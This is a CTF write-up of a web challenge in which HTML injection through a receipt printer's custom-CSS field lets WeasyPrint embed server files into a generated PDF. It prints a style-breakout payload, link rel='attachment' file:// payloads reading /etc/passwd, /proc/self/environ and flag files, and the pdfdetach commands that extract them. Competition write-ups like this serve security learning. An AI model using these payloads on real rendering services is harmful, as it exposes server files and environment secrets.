---
title: Schematics 2025 CTF
date: 2026-01-15
description: What the writeup covers.
event: SCH25 CTF Competition     # shown as a chip
team: XxSaktihengkerwibuTzyxX
pdf: /assets/uploads/writeup.pdf  # optional download button
tags:
  - web
  - cryptography
playlists:
  - Daily CTF
featured: false
og_image: /assets/uploads/cover.png
published: true
---


## Web - Just Print It

![](Pasted%20image%2020261206091358.png)

### Analisis

![](Pasted%20image%2020261206093030.png)

At first glance it looks like it's a normal receipt printer and at first i suspected the vuln was in the custom css feature, and how we can somehow use a webhook to access the main server, but it turns out the vuln actually comes from how the receipt is actually made.

The first breakthrough is when i inspected the response header, sending that to the AI results on them suspecting that it's a WeazyPrint challenge, further verification by running the command

```bash
strings struk-*.pdf | grep -ai 'weasy'
```

![](Pasted%20image%2020261206095853.png)

We'll see that the AIs suspicion is true. With the knowledge (that can be seen in the AI chat messages) that the site allows HTML Injection into the server, the path to flag is now clear. With the already existing knowledge of he short overview of the challenge is: 

```
Discover HTML/CSS Injection into a server-side HTML > Discover the producer is WeasyPrint 60.0 > `<link rel="attachment" href="file://">` reads server files into the PDF > Extract the flag > win
```
### Alasan Metode

As i've explained before, because of multiple finding, that being:
1. Finding out that the receipt printer with its custom css feature is vulnerable to HTML Injection (This is because the CSS I type gets dropped straight into the receipt's HTML)
2. The receipt is actually being rendered into a PDF on the server, not in the browser (This is because the response header came back as a PDF file)
3. The finding that the producer of the PDF is WeasyPrint 60.0 (This is important becuase Weasy supports rel="attachment", which means if i were to add this <link rel="attachment" href="file:///flag.txt"> im basically telling Weasy to go read `/flag.txt` and staple it to the PDF.
### Langkah Penyelesaian
1. Probe the print button, discover that it came back as a PDF file & that the producer is WeasyPrint. (To be honest with you, i didn't know that you can see that the producer was WeasyPrint if you were to use BurpSuite to see the server response (I was way too lazy and ended up using only the network tab in the DevTools / Inspect element tab thingy))
![](Pasted%20image%2020261206143752.png)
2. Validating the producer is WeasyPrint using the command:
```
strings struk-*.pdf | grep -ai 'weasy'
```
![](Pasted%20image%2020261206095853.png)

3. Confirm HTML injection by breaking out of the `<style>` block with a test payload:
```css
</style><div style="font-size:20pt;color:red;font-weight:bold">BREAKOUT-OK</div><style>
```

![](Pasted%20image%2020261206142639.png)

4. Weaponize the HTML injection into a local file read.
```html
</style>
<link rel="attachment" href="file:///etc/passwd">
<link rel="attachment" href="file:///flag.txt">
<link rel="attachment" href="file:///flag">
<link rel="attachment" href="file:///app/flag.txt">
<link rel="attachment" href="file:///proc/self/environ">
<!--
-->
```

![](Pasted%20image%2020261206144538.png)

5. Extract the embedded files from the downloaded PDF and read them:
```bash
# 1. List what got embedded (confirms the file read worked)
pdfdetach -list struk-*.pdf

# 2. Pull all embedded files out into the current folder
pdfdetach -saveall struk-*.pdf

# 3. Read them
cat flag.txt
cat flag
cat passwd
cat environ | tr '\0' '\n'    # /proc/self/environ is null-separated, this makes it readable
```
![](Screenshot%202026-12-05%20130914.png)
### Bukti Pendukung
1. HTML Injection discovery
![](Pasted%20image%2020261206142639.png)
2. Finding out the producer of the receipt (WeasyPrint)
![](Pasted%20image%2020261206095853.png)
3. Verification for the contents of the PDF
![](Pasted%20image%2020261206144734.png)
### AI Source
https://arilo.id/s/1a8e598a-0b99-494e-a537-d87fdf3b8f97
### Solver Script
None were used but i guess
```bash
pdfdetach -list struk-*.pdf      # list the attachments WeasyPrint embedded
pdfdetach -saveall struk-*.pdf   # save them all to the current directory
cat flag.txt                     # read the flag (or app.py / environ, etc.)
```

this can be the solver script for the whole challenge.


Please give us the certificates, no anulir please, if there's any question about our legitimacy then feel free to contact us. Or just me really (@rocksfvcker).